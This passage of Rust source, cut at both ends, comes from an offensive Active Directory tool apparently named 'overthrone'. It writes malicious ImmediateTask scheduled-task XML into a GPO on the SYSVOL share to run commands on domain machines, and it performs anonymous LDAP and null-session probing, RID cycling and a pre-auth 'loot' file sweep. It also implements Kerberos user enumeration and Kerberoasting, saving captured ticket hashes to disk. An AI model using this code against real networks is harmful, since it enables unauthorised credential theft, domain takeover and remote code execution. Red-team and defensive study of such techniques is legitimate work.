                    "{}\\Policies\\{}\\{}\\Preferences\\ScheduledTasks\\ScheduledTasks.xml",
                    domain, gpo, policy_subdir
                )
            };

            let xml = gpo_write::build_immediate_task_xml(&task_name, &command);

            // Create any missing intermediate directories on the SYSVOL share.
            // SMB2 CREATE with FILE_OPEN_IF + FILE_DIRECTORY_FILE handles this atomically.
            // We build each parent directory component and create it in order.
            let dir_prefix = rel_path
                .trim_end_matches("ScheduledTasks.xml")
                .trim_end_matches('\\');
            let mut accum = String::new();
            for component in dir_prefix.split('\\') {
                if component.is_empty() {
                    continue;
                }
                if !accum.is_empty() {
                    accum.push('\\');
                }
                accum.push_str(component);
                if let Err(e) = smb.create_dir(share, &accum).await {
                    banner::print_fail(&format!("Failed to create directory '{}': {}", accum, e));
                    return 1;
                }
            }

            match smb.write_file(share, &rel_path, xml.as_bytes()).await {
                Ok(_) => {
                    banner::print_success(&format!(
                        "ImmediateTask XML written to {}\\{}",
                        share, rel_path
                    ));
                    println!(
                        " {} Waiting for Group Policy refresh (90s default) ...",
                        "[!]".yellow()
                    );
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("SYSVOL write failed: {}", e));
                    1
                }
            }
        }
        GpoAction::Cleanup {
            gpo,
            sysvol: _,
            task_name,
            user_policy,
        } => {
            use overthrone_core::proto::smb::SmbSession;

            let target_dc = dc.clone();
            println!(
                "{} Removing ImmediateTask '{}' from GPO '{}' ...",
                "[*]".bright_black(),
                task_name.cyan(),
                gpo.yellow()
            );

            let smb = match SmbSession::connect(
                &target_dc,
                cli.domain.as_deref().unwrap_or(""),
                &creds.username,
                creds.password().unwrap_or(""),
            )
            .await
            {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect failed: {}", e));
                    return 1;
                }
            };

            let share = "SYSVOL";
            let policy_subdir = if user_policy { "User" } else { "Machine" };
            let domain = cli.domain.as_deref().unwrap_or("");
            let rel_path = if domain.is_empty() {
                format!(
                    "Policies\\{}\\{}\\Preferences\\ScheduledTasks\\ScheduledTasks.xml",
                    gpo, policy_subdir
                )
            } else {
                format!(
                    "{}\\Policies\\{}\\{}\\Preferences\\ScheduledTasks\\ScheduledTasks.xml",
                    domain, gpo, policy_subdir
                )
            };

            match smb.delete_file(share, &rel_path).await {
                Ok(_) => {
                    banner::print_success("ImmediateTask XML removed from SYSVOL");
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("SYSVOL cleanup failed: {}", e));
                    1
                }
            }
        }
    }
}

// cmd_enum
fn persist_enumeration_results(
    result: &overthrone_reaper::runner::ReaperResult,
    loot_dir: &Path,
) -> std::io::Result<Vec<PathBuf>> {
    std::fs::create_dir_all(loot_dir)?;

    let mut written_files = Vec::new();

    let summary_path = loot_dir.join("enumeration_results.json");
    let summary_json = serde_json::to_string_pretty(result)
        .map_err(|e| std::io::Error::other(format!("serialization failure: {e}")))?;
    std::fs::write(&summary_path, summary_json)?;
    written_files.push(summary_path);

    if let Some(powerview_results) = &result.powerview_results {
        let powerview_path = loot_dir.join("powerview_results.json");
        let powerview_json = serde_json::to_string_pretty(powerview_results)
            .map_err(|e| std::io::Error::other(format!("serialization failure: {e}")))?;
        std::fs::write(&powerview_path, powerview_json)?;
        written_files.push(powerview_path);
    }

    Ok(written_files)
}

fn print_powerview_summary(result: &overthrone_reaper::runner::ReaperResult) {
    if let Some(pv) = &result.powerview_results {
        println!();
        println!(" {} PowerView details:", ">".bright_black());
        println!(
            " GPOs: {} | Users: {}",
            pv.gpo_details.len().to_string().green(),
            pv.user_details.len().to_string().green()
        );

        if !pv.gpo_details.is_empty() {
            println!(" {} GPO detail samples:", ">".bright_black());
            for gpo in pv.gpo_details.iter().take(5) {
                println!(
                    " - {} [{}] {}",
                    gpo.display_name.cyan(),
                    gpo.status.yellow(),
                    gpo.path.dimmed()
                );
            }
        }

        if !pv.user_details.is_empty() {
            println!(" {} User detail samples:", ">".bright_black());
            for user in pv.user_details.iter().take(5) {
                println!(
                    " - {} ({}) SID: {}",
                    user.sam_account_name.cyan(),
                    user.distinguished_name.dimmed(),
                    user.sid.dimmed()
                );
            }
        }
    }
}

#[cfg(feature = "reaper")]
async fn cmd_enum(
    cli: &Cli,
    target: EnumTarget,
    _filter: Option<String>,
    _include_disabled: bool,
) -> i32 {
    banner::print_module_banner("ENUMERATION");
    if matches!(
        target,
        EnumTarget::Pre | EnumTarget::Anonymous | EnumTarget::NullSession
    ) {
        return cmd_pre_enum(cli, target).await;
    }

    let creds = match require_creds(cli) {
        Ok(c) => c,
        Err(e) => return e,
    };
    let dc = match require_dc(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };
    let modules = enum_target_modules(&target);
    let config = match make_reaper_config(cli, creds, dc, modules, 500) {
        Ok(c) => c,
        Err(e) => return e,
    };

    match target {
        EnumTarget::Pre | EnumTarget::Anonymous | EnumTarget::NullSession => {
            eprintln!(
                "[!] Internal error: EnumTarget::Pre/Anonymous/NullSession should have been handled before enum dispatch"
            );
            return 1;
        }
        EnumTarget::Users => println!("{}", "Enumerating users...".bright_black()),
        EnumTarget::Computers => println!("{}", "Enumerating computers...".bright_black()),
        EnumTarget::Groups => println!("{}", "Enumerating groups...".bright_black()),
        EnumTarget::Trusts => println!("{}", "Enumerating trusts...".bright_black()),
        EnumTarget::Spns => println!("{}", "Enumerating SPNs...".bright_black()),
        EnumTarget::Asrep => println!(
            "{}",
            "Enumerating AS-REP roastable accounts...".bright_black()
        ),
        EnumTarget::Delegations => println!("{}", "Enumerating delegations...".bright_black()),
        EnumTarget::Gpos => println!("{}", "Enumerating GPOs...".bright_black()),
        EnumTarget::Laps => println!("{}", "Enumerating LAPS-readable secrets...".bright_black()),
        EnumTarget::Policy => {
            println!("{}", "Enumerating password/domain policy...".bright_black())
        }
        EnumTarget::Adcs => println!(
            "{}",
            "Enumerating ADCS templates and configuration...".bright_black()
        ),
        EnumTarget::Dns => println!("{}", "Enumerating AD-Integrated DNS zone...".bright_black()),
        EnumTarget::Audit => {
            return cmd_enum_audit(cli).await;
        }
        EnumTarget::All => println!("{}", "Enumerating all objects...".bright_black()),
    }

    match overthrone_reaper::runner::run_reaper(&config).await {
        Ok(result) => {
            let loot_dir = std::path::PathBuf::from("./loot");
            match persist_enumeration_results(&result, &loot_dir) {
                Ok(files) => {
                    for file in files {
                        banner::print_info(&format!(
                            "Enumeration results saved to {}",
                            file.display()
                        ));
                    }
                }
                Err(e) => {
                    eprintln!(
                        "warn: failed to write enumeration results to '{}': {}",
                        loot_dir.display(),
                        e
                    );
                }
            }

            print_powerview_summary(&result);

            banner::print_success("Enumeration completed");
            0
        }
        Err(e) => {
            banner::print_fail(&format!("Enumeration failed: {}", e));
            1
        }
    }
}

async fn cmd_pre_enum(cli: &Cli, target: EnumTarget) -> i32 {
    let dc = match require_dc(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };

    match target {
        EnumTarget::Pre => {
            println!(
                "{}",
                "Running unified pre-authentication discovery...".bright_black()
            );

            match overthrone_core::scan::preauth_discovery::run_preauth_discovery(&dc).await {
                Ok(result) => {
                    print_preauth_result(&result);

                    // Save to loot directory
                    let loot_dir = std::path::PathBuf::from("./loot");
                    let _ = std::fs::create_dir_all(&loot_dir);
                    let summary_path = loot_dir.join("preauth_discovery.json");
                    if let Ok(json) = serde_json::to_string_pretty(&result) {
                        let _ = std::fs::write(&summary_path, json);
                        banner::print_info(&format!(
                            "Full discovery results saved to {}",
                            summary_path.display()
                        ));
                    }

                    if let Some(domain) = discover_domain_from_rootdse(&dc).await {
                        banner::print_info(&format!(
                            "Discovered domain context from RootDSE: {}",
                            domain
                        ));
                        run_preauth_snaffler(&dc, &domain).await;
                    } else {
                        banner::print_warn(
                            "RootDSE did not expose a domain context; skipping pre-auth loot pass.",
                        );
                    }

                    banner::print_success(&format!(
                        "Pre-auth discovery completed in {}ms (risk score: {}/10)",
                        result.duration_ms, result.summary.risk_score
                    ));
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("Pre-auth discovery failed: {e}"));
                    1
                }
            }
        }
        EnumTarget::Anonymous => match anonymous_ldap_probe(&dc).await {
            Ok(_) => {
                if let Some(domain) = discover_domain_from_rootdse(&dc).await {
                    banner::print_info(&format!(
                        "Discovered domain context from RootDSE: {}",
                        domain
                    ));
                    run_preauth_snaffler(&dc, &domain).await;
                }
                0
            }
            Err(e) => {
                banner::print_fail(&format!("Anonymous LDAP probe failed: {e}"));
                1
            }
        },
        EnumTarget::NullSession => {
            banner::print_info(
                "Attempting null-session RID cycling with default RID range 500-1100.",
            );
            commands_impl::cmd_rid(cli, 500, 1100, true).await
        }
        _ => {
            eprintln!("[!] Internal error: unexpected EnumTarget variant in enum dispatch");
            1
        }
    }
}

fn print_preauth_result(result: &overthrone_core::scan::preauth_discovery::PreAuthDiscoveryResult) {
    #[allow(unused_imports)]
    use overthrone_core::scan::preauth_discovery::*;

    println!();
    println!(" {}", "PORT TRIAGE".bright_cyan().bold());
    if result.port_triage.success {
        for port in &result.port_triage.open_ports {
            let service = port.service.as_deref().unwrap_or("unknown");
            println!(
                " {} {:>5}/tcp {:<7} {}",
                ">".bright_black(),
                port.port,
                "open".green(),
                service
            );
        }
    } else {
        println!(" {}", "Port scan failed or timed out".bright_black());
    }

    println!();
    println!(" {}", "NETBIOS / SMB".bright_cyan().bold());
    if let Some(nbns) = &result.netbios_smb.nbns {
        println!(
            " {} NBNS: computer={}, domain={}, mac={}",
            ">".bright_black(),
            nbns.computer_name,
            nbns.domain_name,
            nbns.mac_address
        );
    }
    if let Some(smb_neg) = &result.netbios_smb.smb_negotiate {
        println!(
            " {} SMB dialect: {}, signing_required={}, signing_enabled={}",
            ">".bright_black(),
            smb_neg.highest_dialect,
            smb_neg.signing_required,
            smb_neg.signing_enabled
        );
        if let Some(os) = &smb_neg.os_name {
            println!(" {} OS: {}", ">".bright_black(), os);
        }
    }
    let sess = &result.netbios_smb.smb_session;
    let shares_str = if sess.accessible_shares.is_empty() {
        "none".to_string()
    } else {
        sess.accessible_shares.join(", ")
    };
    println!(
        " {} SMB session: {}, shares={}",
        ">".bright_black(),
        sess.session_type,
        shares_str
    );

    println!();
    println!(" {}", "LDAP".bright_cyan().bold());
    if let Some(rootdse) = &result.ldap.rootdse_probe {
        if let Some(domain) = &rootdse.dns_domain_name {
            println!(" {} Domain: {}", ">".bright_black(), domain);
        }
        if let Some(host) = &rootdse.dns_host_name {
            println!(" {} DC Host: {}", ">".bright_black(), host);
        }
        if let Some(func) = &rootdse.domain_functionality {
            println!(" {} Functionality: {}", ">".bright_black(), func);
        }
        if !rootdse.supported_sasl_mechanisms.is_empty() {
            println!(
                " {} SASL: {}",
                ">".bright_black(),
                rootdse.supported_sasl_mechanisms.join(", ")
            );
        }
    }
    println!(
        " {} Anonymous bind: {}",
        ">".bright_black(),
        if result.ldap.anonymous_bind {
            "allowed".yellow()
        } else {
            "denied".bright_black()
        }
    );

    println!();
    println!(" {}", "RPC NULL SESSION".bright_cyan().bold());
    if let Some(lsa) = &result.rpc_null_session.lsa_domain_info {
        println!(
            " {} LSA domain: {}, SID={}",
            ">".bright_black(),
            lsa.name,
            lsa.domain_sid.as_deref().unwrap_or("unknown")
        );
    }
    if !result.rpc_null_session.srvsvc_shares.is_empty() {
        println!(
            " {} SRVSVC shares: {}",
            ">".bright_black(),
            result.rpc_null_session.srvsvc_shares.len()
        );
    }
    if !result.rpc_null_session.epmapper_endpoints.is_empty() {
        println!(
            " {} EPMAPPER endpoints: {}",
            ">".bright_black(),
            result.rpc_null_session.epmapper_endpoints.len()
        );
    }

    println!();
    println!(" {}", "COERCION ENDPOINTS".bright_cyan().bold());
    if result.coercion.attempted {
        println!(
            " {} MS-RPRN: {}",
            ">".bright_black(),
            if result.coercion.rprn_available {
                "available".red()
            } else {
                "not available".bright_black()
            }
        );
        println!(
            " {} MS-EFSR: {}",
            ">".bright_black(),
            if result.coercion.efsr_available {
                "available".red()
            } else {
                "not available".bright_black()
            }
        );
        println!(
            " {} DFS-RPC: {}",
            ">".bright_black(),
            if result.coercion.dfs_available {
                "available".red()
            } else {
                "not available".bright_black()
            }
        );
    } else {
        println!(" {}", "Not attempted (RPC port not open)".bright_black());
    }

    println!();
    println!(" {}", "SUMMARY".bright_cyan().bold());
    let summary = &result.summary;
    if let Some(domain) = &summary.domain {
        println!(" {} Domain: {}", ">".bright_black(), domain);
    }
    if let Some(host) = &summary.dc_hostname {
        println!(" {} DC: {}", ">".bright_black(), host);
    }
    if let Some(os) = &summary.os_name {
        println!(" {} OS: {}", ">".bright_black(), os);
    }
    println!(
        " {} SMB signing required: {}",
        ">".bright_black(),
        summary.smb_signing_required
    );
    println!(
        " {} Null session: {}",
        ">".bright_black(),
        if summary.null_session_allowed {
            "allowed".yellow()
        } else {
            "denied".bright_black()
        }
    );
    println!(
        " {} Anonymous LDAP: {}",
        ">".bright_black(),
        if summary.anonymous_ldap {
            "allowed".yellow()
        } else {
            "denied".bright_black()
        }
    );
    println!(
        " {} Coercion possible: {}",
        ">".bright_black(),
        if summary.coercion_possible {
            "yes".red()
        } else {
            "no".green()
        }
    );
    println!(
        " {} Risk score: {}/10",
        ">".bright_black(),
        summary.risk_score
    );
    println!();
}

async fn anonymous_ldap_probe(dc: &str) -> std::result::Result<bool, String> {
    use ldap3::{LdapConnAsync, LdapConnSettings, Scope, SearchEntry};

    let url = format!("ldap://{}:389", dc);
    let settings = LdapConnSettings::new().set_conn_timeout(std::time::Duration::from_secs(5));
    let (conn, mut ldap) = LdapConnAsync::with_settings(settings, &url)
        .await
        .map_err(|e| format!("connect to {url} failed: {e}"))?;
    overthrone_core::proto::ldap::spawn_ldap_driver(conn);

    let bind = ldap
        .simple_bind("", "")
        .await
        .map_err(|e| format!("anonymous bind request failed: {e}"))?;
    if bind.rc != 0 {
        banner::print_info(&format!(
            "Anonymous LDAP bind rejected by {} (rc={} {}).",
            dc,
            bind.rc,
            ldap_result_label(bind.rc)
        ));
        let _ = ldap.unbind().await;
        return Ok(false);
    }

    banner::print_success(&format!("Anonymous LDAP bind allowed on {}", dc));
    let attrs = vec![
        "defaultNamingContext",
        "configurationNamingContext",
        "rootDomainNamingContext",
        "dnsHostName",
        "ldapServiceName",
        "domainFunctionality",
        "forestFunctionality",
        "domainControllerFunctionality",
        "supportedLDAPVersion",
        "supportedSASLMechanisms",
    ];
    let (entries, _) = ldap
        .search("", Scope::Base, "(objectClass=*)", attrs)
        .await
        .map_err(|e| format!("RootDSE search failed: {e}"))?
        .success()
        .map_err(|e| format!("RootDSE search rejected: {e}"))?;

    for entry in entries {
        let entry = SearchEntry::construct(entry);
        println!(" {}", "RootDSE".bright_black());
        for attr in [
            "defaultNamingContext",
            "configurationNamingContext",
            "rootDomainNamingContext",
            "dnsHostName",
            "ldapServiceName",
            "domainFunctionality",
            "forestFunctionality",
            "domainControllerFunctionality",
            "supportedLDAPVersion",
            "supportedSASLMechanisms",
        ] {
            if let Some(values) = entry.attrs.get(attr) {
                println!(" {:<35} {}", attr, values.join(", "));
            }
        }
    }

    let _ = ldap.unbind().await;
    Ok(true)
}

#[allow(dead_code)]
async fn anonymous_ldaps_probe(dc: &str) -> std::result::Result<bool, String> {
    use ldap3::{LdapConnAsync, LdapConnSettings, Scope, SearchEntry};

    let url = format!("ldaps://{}:636", dc);
    let settings = LdapConnSettings::new()
        .set_conn_timeout(std::time::Duration::from_secs(5))
        .set_no_tls_verify(true);
    let (conn, mut ldap) = LdapConnAsync::with_settings(settings, &url)
        .await
        .map_err(|e| format!("connect to {url} failed: {e}"))?;
    overthrone_core::proto::ldap::spawn_ldap_driver(conn);

    let bind = ldap
        .simple_bind("", "")
        .await
        .map_err(|e| format!("anonymous LDAPS bind request failed: {e}"))?;
    if bind.rc != 0 {
        banner::print_info(&format!(
            "Anonymous LDAPS bind rejected by {} (rc={} {}).",
            dc,
            bind.rc,
            ldap_result_label(bind.rc)
        ));
        let _ = ldap.unbind().await;
        return Ok(false);
    }

    banner::print_success(&format!("Anonymous LDAPS bind allowed on {}", dc));
    let attrs = vec![
        "defaultNamingContext",
        "configurationNamingContext",
        "rootDomainNamingContext",
        "dnsHostName",
        "ldapServiceName",
        "supportedLDAPVersion",
    ];
    let (entries, _) = ldap
        .search("", Scope::Base, "(objectClass=*)", attrs)
        .await
        .map_err(|e| format!("LDAPS RootDSE search failed: {e}"))?
        .success()
        .map_err(|e| format!("LDAPS RootDSE search rejected: {e}"))?;

    for entry in entries {
        let entry = SearchEntry::construct(entry);
        println!(" {}", "RootDSE over LDAPS".bright_black());
        for attr in [
            "defaultNamingContext",
            "configurationNamingContext",
            "rootDomainNamingContext",
            "dnsHostName",
            "ldapServiceName",
            "supportedLDAPVersion",
        ] {
            if let Some(values) = entry.attrs.get(attr) {
                println!(" {:<35} {}", attr, values.join(", "));
            }
        }
    }

    let _ = ldap.unbind().await;
    Ok(true)
}

#[allow(dead_code)]
async fn smb_null_probe(dc: &str) -> std::result::Result<bool, String> {
    let session = overthrone_core::proto::smb::SmbSession::connect(dc, "", "", "")
        .await
        .map_err(|e| format!("SMB null session connect failed: {e}"))?;

    let checks = session
        .check_share_access(&["IPC$", "NETLOGON", "SYSVOL", "C$", "ADMIN$"])
        .await;

    let readable: Vec<String> = checks
        .iter()
        .filter(|r| r.readable)
        .map(|r| r.share_name.clone())
        .collect();

    banner::print_success(&format!(
        "SMB null session allowed on {} (readable shares: {})",
        dc,
        if readable.is_empty() {
            "none".to_string()
        } else {
            readable.join(", ")
        }
    ));
    Ok(!readable.is_empty())
}

async fn discover_domain_from_rootdse(dc: &str) -> Option<String> {
    use ldap3::{LdapConnAsync, LdapConnSettings, Scope, SearchEntry};

    let url = format!("ldap://{}:389", dc);
    let settings = LdapConnSettings::new().set_conn_timeout(std::time::Duration::from_secs(4));
    let (conn, mut ldap) = LdapConnAsync::with_settings(settings, &url).await.ok()?;
    overthrone_core::proto::ldap::spawn_ldap_driver(conn);

    let bind = ldap.simple_bind("", "").await.ok()?;
    if bind.rc != 0 {
        let _ = ldap.unbind().await;
        return None;
    }

    let (entries, _) = ldap
        .search(
            "",
            Scope::Base,
            "(objectClass=*)",
            vec!["defaultNamingContext"],
        )
        .await
        .ok()?
        .success()
        .ok()?;

    let domain = entries.into_iter().find_map(|entry| {
        let se = SearchEntry::construct(entry);
        se.attrs
            .get("defaultNamingContext")
            .and_then(|values| values.first())
            .map(|dn| {
                dn.split(',')
                    .filter_map(|part| part.trim().strip_prefix("DC="))
                    .collect::<Vec<_>>()
                    .join(".")
            })
            .filter(|domain| !domain.is_empty())
    });

    let _ = ldap.unbind().await;
    domain
}

async fn run_preauth_snaffler(dc: &str, domain: &str) {
    banner::print_module_banner("PREAUTH LOOT");
    let normalized_domain = domain.trim().to_string();
    if normalized_domain.is_empty() {
        banner::print_warn(
            "Domain is unknown; running anonymous Snaffler bootstrap with empty domain context.",
        );
    }

    let config = ReaperConfig {
        dc_ip: dc.to_string(),
        domain: normalized_domain.clone(),
        base_dn: if normalized_domain.is_empty() {
            String::new()
        } else {
            ReaperConfig::base_dn_from_domain(&normalized_domain)
        },
        username: String::new(),
        password: Some(String::new()),
        nt_hash: None,
        modules: vec!["snaffler".to_string()],
        page_size: 500,
        use_ldaps: false,
    };

    match overthrone_reaper::snaffler::run_snaffler(&config).await {
        Ok(findings) => {
            if findings.is_empty() {
                banner::print_info("Pre-auth loot pass found no interesting files.");
            } else {
                banner::print_success(&format!(
                    "Pre-auth loot pass found {} interesting files",
                    findings.len()
                ));
                let loot_dir = std::path::PathBuf::from("./loot");
                let _ = std::fs::create_dir_all(&loot_dir);
                let summary_path = loot_dir.join("preauth_snaffler_findings.json");
                if let Ok(json) = serde_json::to_string_pretty(&findings) {
                    let _ = std::fs::write(&summary_path, json);
                    banner::print_info(&format!(
                        "Pre-auth findings saved to {}",
                        summary_path.display()
                    ));
                }
            }
        }
        Err(e) => {
            banner::print_warn(&format!(
                "Pre-auth loot pass failed (continuing autopwn): {}",
                e
            ));
        }
    }
}

#[allow(dead_code)]
fn ad_port_label(port: u16) -> &'static str {
    match port {
        88 => "Kerberos",
        135 => "RPC endpoint mapper",
        139 => "NetBIOS session service",
        389 => "LDAP",
        445 => "SMB",
        464 => "Kerberos password change",
        636 => "LDAPS",
        3268 => "Global Catalog LDAP",
        3269 => "Global Catalog LDAPS",
        3389 => "RDP",
        5985 => "WinRM HTTP",
        5986 => "WinRM HTTPS",
        9389 => "AD Web Services",
        _ => "unknown",
    }
}

fn ldap_result_label(rc: u32) -> &'static str {
    match rc {
        0 => "success",
        1 => "operationsError",
        2 => "protocolError",
        3 => "timeLimitExceeded",
        4 => "sizeLimitExceeded",
        8 => "strongAuthRequired",
        32 => "noSuchObject",
        49 => "invalidCredentials",
        50 => "insufficientAccessRights",
        53 => "unwillingToPerform",
        _ => "see LDAP result code",
    }
}

fn enum_target_modules(target: &EnumTarget) -> Vec<String> {
    let modules: &[&str] = match target {
        EnumTarget::Pre | EnumTarget::Anonymous | EnumTarget::NullSession => &[],
        EnumTarget::Users => &["users"],
        EnumTarget::Computers => &["computers"],
        EnumTarget::Groups => &["groups"],
        EnumTarget::Trusts => &["trusts"],
        EnumTarget::Spns => &["spns"],
        EnumTarget::Asrep => &["users"],
        EnumTarget::Delegations => &["delegations"],
        EnumTarget::Gpos => &["gpos"],
        EnumTarget::Laps => &["laps"],
        EnumTarget::Policy => &["policy"],
        EnumTarget::Adcs => &["adcs"],
        EnumTarget::Dns => &["dns"],
        EnumTarget::Audit => &[],
        EnumTarget::All => &[],
    };

    modules.iter().map(|module| (*module).to_string()).collect()
}

/// Audit enumeration coverage and recommend missing techniques.
async fn cmd_enum_audit(cli: &Cli) -> i32 {
    banner::print_module_banner("ENUM AUDIT");

    let dc = match require_dc(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };

    let checks: Vec<(&str, &str)> = vec![
        ("Users", "Enumerate domain users (PowerView / LDAP)"),
        ("Computers", "Enumerate domain computers and OS versions"),
        ("Groups", "Enumerate domain groups and memberships"),
        ("Trusts", "Enumerate domain/forest trusts"),
        ("SPNs", "Enumerate Kerberos SPNs for Kerberoasting"),
        ("AS-REP", "Enumerate accounts without pre-authentication"),
        (
            "Delegations",
            "Enumerate constrained/unconstrained/RBCD delegation",
        ),
        ("GPOs", "Enumerate Group Policy Objects and links"),
        ("LAPS", "Enumerate LAPS-readable machines"),
        ("ADCS", "Enumerate certificate templates and CA config"),
        (
            "DNS",
            "Enumerate AD-Integrated DNS zone for wildcard/poisoning",
        ),
        ("ACLs", "Enumerate dangerous ACLs and attack paths"),
        ("Sessions", "Enumerate active sessions and logged-on users"),
        ("BloodHound", "Import SharpHound JSON for graph analysis"),
        (
            "LDAP signing",
            "Check if LDAP signing/channel binding is enforced",
        ),
        (
            "Pre-auth",
            "Run anonymous/null-session pre-authentication discovery",
        ),
    ];

    if commands_impl::wants_json(cli) {
        return commands_impl::emit_json(
            cli,
            serde_json::json!({
                "status": "success",
                "target": dc,
                "coverage_checklist": checks.iter().map(|(n, d)| serde_json::json!({
                    "name": n,
                    "description": d,
                })).collect::<Vec<_>>(),
            }),
        );
    }

    println!(" {} DC: {}", ">".bright_black(), dc.cyan());
    println!(
        "\n{} Latest enumeration coverage checklist:",
        "[*]".bright_blue()
    );
    for (name, desc) in &checks {
        println!(
            "   {} {} -- {}",
            "+".bright_green(),
            name.bright_cyan(),
            desc.bright_black()
        );
    }
    println!("\n{} CLI quick-reference:", "[*]".bright_blue());
    println!("   ovt enum users");
    println!("   ovt enum adcs");
    println!("   ovt enum dns");
    println!("   ovt pv all");
    println!("   ovt scan --targets <dc> --ad-only");
    println!("   ovt bh import -f <SharpHound.zip>");

    banner::print_success("Enumeration audit complete");
    0
}

// cmd_kerberos
#[cfg(feature = "hunter")]
async fn cmd_kerberos(cli: &Cli, action: KerberosAction) -> i32 {
    let _ = crate::loot::ensure_loot_dir();
    banner::print_module_banner("KERBEROS");

    // UserEnum is a zero-knowledge operation -- no credentials needed
    if let KerberosAction::UserEnum {
        ref userlist,
        ref output,
        delay,
        concurrency,
        use_ldap,
        resume,
        ref checkpoint,
    } = action
    {
        let dc = match require_dc(cli) {
            Ok(d) => d,
            Err(e) => return e,
        };
        let domain = match cli.domain.as_deref() {
            Some(d) => d,
            None => {
                banner::print_fail("--domain is required");
                return 1;
            }
        };

        let effective_userlist = userlist.as_deref().or(cli.user_list.as_deref());
        let checkpoint_path = checkpoint.as_ref().map(std::path::PathBuf::from);
        let uc = overthrone_hunter::UserEnumConfig {
            userlist: effective_userlist
                .map(std::path::PathBuf::from)
                .unwrap_or_default(),
            output_file: output.as_ref().map(std::path::PathBuf::from),
            save_asrep_hashes: true,
            concurrency,
            use_ldap,
            checkpoint_path,
            resume,
            live_output: true,
        };

        return match overthrone_hunter::userenum::run(&dc, domain, &uc, delay).await {
            Ok(result) => {
                let total = result.valid_users.len() + result.no_preauth_users.len();
                if total > 0 {
                    banner::print_success(&format!(
                        "{} valid user(s) discovered ({} with AS-REP hash)",
                        total,
                        result.no_preauth_users.len()
                    ));
                    0
                } else {
                    banner::print_fail("No valid users found");
                    1
                }
            }
            Err(e) => {
                banner::print_fail(&format!("User enumeration failed: {}", e));
                1
            }
        };
    }

    let dc = match require_dc(cli) {
        Ok(d) => d,
        Err(e) => return e,
    };

    match action {
        KerberosAction::Roast {
            spn,
            downgrade_rc4,
            resume,
            checkpoint,
        } => {
            use overthrone_core::checkpoint::Checkpoint;
            use overthrone_core::proto::kerberos;
            let creds = match require_creds(cli) {
                Ok(c) => c,
                Err(e) => return e,
            };
            let (secret, use_hash) = match creds.secret_and_hash_flag() {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };
            // Step 1: Get a TGT (with cache-first logic)
            let tgt = match crate::commands_impl::get_cached_tgt(
                &dc,
                &creds.domain,
                &creds.username,
                &secret,
                use_hash,
                false,
            )
            .await
            {
                Ok(t) => t,
                Err(e) => {
                    banner::print_fail(&format!("TGT request failed: {}", e));
                    return 1;
                }
            };
            println!(
                "{} TGT obtained for {}@{}",
                "[+]".green(),
                creds.username.cyan(),
                creds.domain.cyan()
            );

            let spns: Vec<String> = if let Some(target_spn) = spn {
                vec![target_spn]
            } else {
                // Enumerate SPNs via LDAP
                println!("{}", " Enumerating SPNs via LDAP...".bright_black());
                let hunt_config = overthrone_hunter::HuntConfig {
                    dc_ip: dc.clone(),
                    domain: creds.domain.clone(),
                    username: creds.username.clone(),
                    secret: secret.clone(),
                    use_hash,
                    base_dn: None,
                    use_ldaps: false,
                    output_dir: std::path::PathBuf::from("./loot"),
                    concurrency: 10,
                    timeout: 30,
                    jitter_ms: 0,
                    tgt: Some(tgt.clone()),
                };
                let ckpt_path = checkpoint
                    .clone()
                    .map(std::path::PathBuf::from)
                    .unwrap_or_else(|| {
                        overthrone_core::checkpoint::checkpoint_path(
                            None,
                            "kerberoast",
                            &creds.domain,
                            &dc,
                        )
                    });
                let kc = overthrone_hunter::kerberoast::KerberoastConfig {
                    downgrade_to_rc4: downgrade_rc4,
                    checkpoint_path: Some(ckpt_path),
                    resume,
                    live_output: true,
                    ..Default::default()
                };
                match overthrone_hunter::kerberoast::run(&hunt_config, &kc).await {
                    Ok(result) => {
                        if result.hashes.is_empty() {
                            banner::print_fail("No kerberoastable accounts found");
                            return 1;
                        }
                        println!(
                            "{} Kerberoast complete: {} hashes captured",
                            "[+]".green(),
                            result.hashes.len()
                        );
                        let _ = crate::loot::ensure_loot_dir();
                        let mut hash_content = String::new();
                        for h in &result.hashes {
                            println!(
                                "{} {}: {}",
                                "[+]".green(),
                                h.spn.cyan(),
                                &h.hash_string[..80.min(h.hash_string.len())]
                            );
                            hash_content.push_str(&h.hash_string);
                            hash_content.push('\n');
                        }
                        let hash_file = match crate::loot::save_text("kerberoast", &hash_content) {
                            Ok(p) => p,
                            Err(_) => std::path::PathBuf::from("./loot/kerberoast_hashes.txt"),
                        };
                        banner::print_success(&format!(
                            "Hashes written to {}",
                            hash_file.display()
                        ));
                        return 0;
                    }
                    Err(e) => {
                        banner::print_fail(&format!("Kerberoast failed: {}", e));
                        return 1;
                    }
                }
            };

            // Roast specific SPN(s) with checkpoint support
            let ckpt_path_single = checkpoint
                .clone()
                .map(std::path::PathBuf::from)
                .unwrap_or_else(|| {
                    overthrone_core::checkpoint::checkpoint_path(
                        None,
                        "kerberoast-single",
                        &creds.domain,
                        &dc,
                    )
                });
            let mut ckpt_single = if resume && ckpt_path_single.exists() {
                let c = Checkpoint::load_or_new(
                    &ckpt_path_single,
                    "kerberoast-single",
                    &dc,
                    &creds.domain,
                    spns.len(),
                );
                println!(
                    " Resuming kerberoast from checkpoint: {} ({} prior)",
                    ckpt_path_single.display(),
                    c.results().len()
                );
                c
            } else {
                Checkpoint::load_or_new(
                    &ckpt_path_single,
                    "kerberoast-single",
                    &dc,
                    &creds.domain,
                    spns.len(),
                )
            };

            let mut success = false;
            let _ = crate::loot::ensure_loot_dir();
            let mut all_hashes = String::new();
            let to_roast: Vec<&String> = if resume {
                spns.iter()
                    .filter(|s| !ckpt_single.is_processed(s))
                    .collect()
            } else {
                spns.iter().collect()
            };
            for target_spn in &to_roast {
                print!(
                    "\r Kerberoasting: {}/{} {} ",
                    ckpt_single.processed_count() + 1,
                    spns.len(),
                    target_spn
                );
                let _ = std::io::Write::flush(&mut std::io::stdout());

                match kerberos::kerberoast(&dc, &tgt, target_spn).await {
                    Ok(hash) => {
                        println!();
                        println!(
                            "{} Hash: {}",
                            "[+]".green(),
                            &hash.hash_string[..80.min(hash.hash_string.len())]
                        );
                        all_hashes.push_str(&hash.hash_string);
                        all_hashes.push('\n');
                        success = true;
